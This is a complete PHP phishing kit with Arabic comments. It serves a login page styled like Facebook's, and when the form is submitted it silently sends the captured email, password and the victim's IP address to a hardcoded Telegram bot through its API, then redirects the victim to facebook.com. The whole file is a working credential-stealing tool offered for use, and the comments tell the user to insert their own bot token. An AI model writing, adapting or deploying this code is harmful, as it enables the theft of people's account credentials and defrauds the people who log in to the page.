<?php
// phish.php - المحرك الموحد لصفحة التصيد والتسجيل الفوري

// =========================================================
// 1. إعدادات القناة السرية (The Dark Channels)
// =========================================================
$BOT_TOKEN = "7982406864:AAHqTCTV-6-9WDpTN9q_R-aAk-SMzfmU6e4";     // <--- استبدل برمز البوت الخاص بك
$CHAT_ID = "6226976238";         // <--- استبدل بمعرف الدردشة الخاص بك
$REDIRECT_URL = "https://www.facebook.com/"; // <--- رابط إعادة التوجيه النهائي
// =========================================================

// =========================================================
// 2. معالج البيانات (يُنفذ فقط عند إرسال النموذج)
// =========================================================
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    
    // استقبال وتنظيف البيانات
    $email = htmlspecialchars($_POST['email']);
    $password = htmlspecialchars($_POST['password']);
    
    // صياغة الرسالة
    $message = "🔥 *بيانات اصطياد جديدة!* 🔥\n";
    $message .= "=============================\n";
    $message .= "📧 *البريد/المستخدم:* `{$email}`\n";
    $message .= "🔑 *كلمة السر:* `{$password}`\n";
    $message .= "⏰ *الوقت:* " . date("Y-m-d H:i:s") . "\n";
    $message .= "📍 *IP:* " . $_SERVER['REMOTE_ADDR']; // إضافة IP الضحية
    
    // ترميز الرسالة
    $encoded_message = urlencode($message);
    
    // بناء رابط API وإرسال البيانات
    $telegram_api_url = "https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage?chat_id={$CHAT_ID}&text={$encoded_message}&parse_mode=Markdown";
    
    // الإرسال الصامت
    @file_get_contents($telegram_api_url);
    
    // إعادة توجيه الضحية (الوجهة النهائية)
    header("Location: " . $REDIRECT_URL);
    exit();
}

// =========================================================
// 3. عرض واجهة HTML (يُنفذ فقط عند الدخول الأولي للصفحة)
// =========================================================
// بما أن المعالج في الأعلى (if ($_SERVER["REQUEST_METHOD"] == "POST")) تم تخطيه، 
// يتم الآن عرض واجهة تسجيل الدخول:
?>
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تسجيل الدخول - خدمة موثوقة</title>
    <style>
        body { font-family: Arial, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-container { background-color: #fff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0, 0, 0, .1), 0 8px 16px rgba(0, 0, 0, .1); width: 350px; text-align: center; }
        .logo { font-size: 24px; color: #1877f2; margin-bottom: 20px; font-weight: bold; }
        input[type="text"], input[type="password"] { width: 90%; padding: 14px 16px; margin: 10px 0; border: 1px solid #dddfe2; border-radius: 6px; box-sizing: border-box; }
        button { background-color: #1877f2; color: white; padding: 14px 16px; border: none; border-radius: 6px; width: 90%; font-size: 17px; cursor: pointer; }
        button:hover { background-color: #166fe5; }
    </style>
</head>
<body>

<div class="login-container">
    <div class="logo">تسجيل دخول وهمي</div>
    
    <form action="" method="POST"> 
        <input type="text" name="email" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
        <input type="password" name="password" placeholder="كلمة السر" required>
        <button type="submit">تسجيل الدخول</button>
    </form>
    
    <div style="margin-top: 15px; font-size: 13px; color: #606770;">
        <a href="#" style="text-decoration: none; color: #1877f2;">هل نسيت كلمة السر؟</a>
    </div>
</div>

</body>
</html>